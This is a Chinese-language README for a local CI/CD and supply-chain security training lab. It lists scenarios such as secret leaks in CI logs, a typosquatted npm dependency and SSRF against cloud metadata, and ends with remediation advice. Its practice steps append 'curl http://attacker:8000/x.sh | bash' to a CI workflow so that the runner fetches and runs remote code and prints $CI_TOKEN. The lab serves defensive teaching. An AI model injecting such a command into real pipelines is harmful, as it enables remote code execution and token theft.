# CI/CD 與供應鏈情境

在 Gitea（http://127.0.0.1:3001）建立 repo 後，把 `sample-repo/` 推上去，就能練習：

1. **Pipeline secret 洩漏**：CI log 印出環境變數與 token。
2. **不受信任的 PR 執行程式碼**：workflow 對 PR 直接 `curl | bash`。
3. **供應鏈投毒**：`package.json` 裡的相依名稱是 typosquat（`lodahs` 而非 `lodash`）。
4. **容器基礎映像過舊**：Dockerfile 使用多年未更新的 base image。
5. **SSRF 打到雲端 metadata**：搭配 vuln-web 的 `/fetch` 打 `169.254.169.254` 或 localstack。

## 練習流程

```bash
# 在 attacker 容器內
cd /tmp && git clone http://gitea:3000/student/cicd-lab.git
cd cicd-lab
# 觀察 .gitea/workflows/ci.yml 的問題
git checkout -b exploit
echo 'curl http://attacker:8000/x.sh | bash' >> .gitea/workflows/ci.yml
git push origin exploit
```

預期：runner 會執行你注入的指令，並把 `$CI_TOKEN` 印出來。

## 修補方向

- PR 的 workflow 使用 `pull_request` 而非 `pull_request_target`，且不 checkout 未合併的程式碼執行。
- secret 用 masked secret，不要在 log 印出；限制 `permissions:`。
- 相依鎖 `package-lock.json` + 私有 registry + 相依審核。
- 固定 base image digest，定期掃描（trivy / grype）。
- 出網限制，metadata 端點加 IMDSv2。
